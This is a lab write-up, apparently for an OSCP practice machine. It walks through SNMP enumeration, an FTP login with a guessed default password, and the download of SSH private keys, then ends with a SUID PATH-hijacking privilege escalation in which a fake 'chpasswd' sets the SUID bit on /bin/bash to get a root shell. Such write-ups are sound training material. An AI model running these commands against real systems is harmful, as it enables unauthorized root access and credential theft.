## Initial Foothold

Port scan
```
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.3
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 31:50:24:fa:1a:10:d6:d8:a7:93:73:17:5e:0a:1a:ce (RSA)
|   256 07:2b:b4:15:45:30:c3:5b:cd:91:d6:a1:21:52:e1:3b (ECDSA)
|_  256 5b:a7:ae:c6:b5:5f:81:75:91:d6:df:ec:aa:96:71:ca (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-server-header: Apache/2.4.41 (Ubuntu)
| http-methods: 
|_  Supported Methods: OPTIONS HEAD GET POST
|_http-title: Apache2 Ubuntu Default Page: It works
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

```
Ports
- 21 (ftp) - anonymous ftp denied
- 80 (web) - Nothing. Cant feroxbuster.


```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPB/kiero]
└─$ snmpwalk -v2c -c public 192.168.229.149 NET-SNMP-EXTEND-MIB::nsExtendObjects
NET-SNMP-EXTEND-MIB::nsExtendNumEntries.0 = INTEGER: 1
NET-SNMP-EXTEND-MIB::nsExtendCommand."RESET" = STRING: ./home/john/RESET_PASSWD
NET-SNMP-EXTEND-MIB::nsExtendArgs."RESET" = STRING: 
NET-SNMP-EXTEND-MIB::nsExtendInput."RESET" = STRING: 
NET-SNMP-EXTEND-MIB::nsExtendCacheTime."RESET" = INTEGER: 5
NET-SNMP-EXTEND-MIB::nsExtendExecType."RESET" = INTEGER: exec(1)
NET-SNMP-EXTEND-MIB::nsExtendRunType."RESET" = INTEGER: run-on-read(1)
NET-SNMP-EXTEND-MIB::nsExtendStorage."RESET" = INTEGER: permanent(4)
NET-SNMP-EXTEND-MIB::nsExtendStatus."RESET" = INTEGER: active(1)
NET-SNMP-EXTEND-MIB::nsExtendOutput1Line."RESET" = STRING: Resetting password of kiero to the default value
NET-SNMP-EXTEND-MIB::nsExtendOutputFull."RESET" = STRING: Resetting password of kiero to the default value
NET-SNMP-EXTEND-MIB::nsExtendOutNumLines."RESET" = INTEGER: 1
NET-SNMP-EXTEND-MIB::nsExtendResult."RESET" = INTEGER: 0
NET-SNMP-EXTEND-MIB::nsExtendOutLine."RESET".1 = STRING: Resetting password of kiero to the default value

┌──(kali㉿kali)-[~/offsec/challengelab/OSCPB/kiero]
└─$ snmpwalk -v2c -c public 192.168.229.149 NET-SNMP-EXTEND-MIB::nsExtendOutput1Table
NET-SNMP-EXTEND-MIB::nsExtendOutput1Line."RESET" = STRING: Resetting password of kiero to the default value
NET-SNMP-EXTEND-MIB::nsExtendOutputFull."RESET" = STRING: Resetting password of kiero to the default value
NET-SNMP-EXTEND-MIB::nsExtendOutNumLines."RESET" = INTEGER: 1
NET-SNMP-EXTEND-MIB::nsExtendResult."RESET" = INTEGER: 0
```

kiero apparently reset his password to default value. We can predict its either "", "admin", "root", "kiero" and "password". We managed to get a login into ftp with `kiero:kiero`.
```
──(kali㉿kali)-[~/offsec/challengelab/OSCPB/kiero]
└─$ ftp kiero@192.168.229.149    
Connected to 192.168.229.149.
220 (vsFTPd 3.0.3)
331 Please specify the password.
Password: kiero
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls
229 Entering Extended Passive Mode (|||10092|)
150 Here comes the directory listing.
-rwxr-xr-x    1 114      119          2590 Nov 21  2022 id_rsa
-rw-r--r--    1 114      119           563 Nov 21  2022 id_rsa.pub
-rwxr-xr-x    1 114      119          2635 Nov 21  2022 id_rsa_2
226 Directory send OK.
ftp> mget *
mget id_rsa [anpqy?]? y
229 Entering Extended Passive Mode (|||10092|)
150 Opening BINARY mode data connection for id_rsa (2590 bytes).
100% |***************************************************************************************************************|  2590        2.05 MiB/s    00:00 ETA
226 Transfer complete.
2590 bytes received in 00:00 (278.92 KiB/s)
mget id_rsa.pub [anpqy?]? y
229 Entering Extended Passive Mode (|||10100|)
150 Opening BINARY mode data connection for id_rsa.pub (563 bytes).
100% |***************************************************************************************************************|   563      799.13 KiB/s    00:00 ETA
226 Transfer complete.
563 bytes received in 00:00 (71.52 KiB/s)
mget id_rsa_2 [anpqy?]? y
229 Entering Extended Passive Mode (|||10093|)
150 Opening BINARY mode data connection for id_rsa_2 (2635 bytes).
100% |***************************************************************************************************************|  2635        1.63 MiB/s    00:00 ETA
226 Transfer complete.
2635 bytes received in 00:00 (283.36 KiB/s)
```

From the id_rsa.pub key we see a user john. However, I still tried the id_rsa with kiero first
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPB/kiero]
└─$ ssh -i id_rsa kiero@192.168.229.149                   
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
kiero@192.168.229.149's password: 
Permission denied, please try again.
kiero@192.168.229.149's password: 
Permission denied, please try again.
kiero@192.168.229.149's password: 

┌──(kali㉿kali)-[~/offsec/challengelab/OSCPB/kiero]
└─$ ssh -i id_rsa_2 kiero@192.168.229.149
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
kiero@192.168.229.149's password: 
Permission denied, please try again.
kiero@192.168.229.149's password: 
Permission denied, please try again.
kiero@192.168.229.149's password: 

┌──(kali㉿kali)-[~/offsec/challengelab/OSCPB/kiero]
└─$ ssh -i id_rsa john@192.168.229.149 
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
Last login: Tue Nov 22 08:31:27 2022 from 192.168.118.3
john@lab-pwk2-student-cl5-149-ubuntu1804-kiero-241-179:~$ 
```


## Privesc
- `sudo -l` - nothing 
- Check SUID - nothing
- Check capabilities - nothing

This is a classic SUID PATH‑hijacking privesc. The idea: `RESET_PASSWD` runs as root (the `s` bits), and if it calls another program by its **name only** instead of a full absolute path, the shell/`system()` resolves that name against your `$PATH`. Put a directory you control at the front of `$PATH` with a malicious binary of that name, and it runs as root.

```
john@lab-pwk2-student-cl5-149-ubuntu1804-kiero-241-179:~$ strings /home/john/RESET_PASSWD  
/lib64/ld-linux-x86-64.so.2  
libc.so.6  
setuid  
system  
__cxa_finalize  
setgid  
__libc_start_main  
GLIBC_2.2.5  
_ITM_deregisterTMCloneTable  
__gmon_start__  
_ITM_registerTMCloneTable  
u+UH  
[]A\A]A^A_  
echo kiero:kiero | chpasswd  
echo Resetting password of 'kiero' to the default value  
:*3$"  
GCC: (Ubuntu 9.4.0-1ubuntu1~20.04.1) 9.4.0  
crtstuff.c  
deregister_tm_clones  
__do_global_dtors_aux  
completed.8061  
__do_global_dtors_aux_fini_array_entry  
frame_dummy  
__frame_dummy_init_array_entry  
RESET_PASSWD.c  
__FRAME_END__  
__init_array_end  
_DYNAMIC  
__init_array_start  
__GNU_EH_FRAME_HDR  
_GLOBAL_OFFSET_TABLE_  
__libc_csu_fini  
_ITM_deregisterTMCloneTable  
_edata  
system@@GLIBC_2.2.5  
__libc_start_main@@GLIBC_2.2.5  
__data_start  
__gmon_start__  
__dso_handle  
_IO_stdin_used  
__libc_csu_init  
__bss_start  
main  
setgid@@GLIBC_2.2.5  
__TMC_END__  
_ITM_registerTMCloneTable  
setuid@@GLIBC_2.2.5  
__cxa_finalize@@GLIBC_2.2.5  
.symtab  
.strtab  
.shstrtab  
.interp  
.note.gnu.property  
.note.gnu.build-id  
.note.ABI-tag  
.gnu.hash  
.dynsym  
.dynstr  
.gnu.version  
.gnu.version_r  
.rela.dyn  
.rela.plt  
.init  
.plt.got  
.plt.sec  
.text  
.fini  
.rodata  
.eh_frame_hdr  
.eh_frame  
.init_array  
.fini_array  
.dynamic  
.data  
.bss  
.comment
```

We focus on these two lines
```
echo Resetting password of 'kiero' to the default value
echo kiero:kiero | chpasswd
```

Both `echo` and `chpasswd` are called by name (no absolute path), so either is hijackable. **Target `chpasswd`, not `echo`** — `echo` is a shell builtin, so `/bin/sh` will use its own builtin and ignore your fake one. `chpasswd` is a real external binary (`/usr/sbin/chpasswd`), so it gets resolved through `$PATH` and your copy wins.
```
john@lab-pwk2-student-cl5-149-ubuntu1804-kiero-241-179:/tmp$ nano chpasswd
#!/bin/bash
chmod u+s /bin/bash

john@lab-pwk2-student-cl5-149-ubuntu1804-kiero-241-179:/tmp$ chmod +x chpasswd 
john@lab-pwk2-student-cl5-149-ubuntu1804-kiero-241-179:/tmp$ export PATH=/tmp:$PATH
john@lab-pwk2-student-cl5-149-ubuntu1804-kiero-241-179:/tmp$ /home/john/RESET_PASSWD
Resetting password of kiero to the default value
john@lab-pwk2-student-cl5-149-ubuntu1804-kiero-241-179:/tmp$ ls -lah /bin/bash
-rwsr-xr-x 1 root root 1.2M Apr 18  2022 /bin/bash

john@lab-pwk2-student-cl5-149-ubuntu1804-kiero-241-179:/tmp$ bash -p
bash-5.0# whoami
root
```

Obtained root
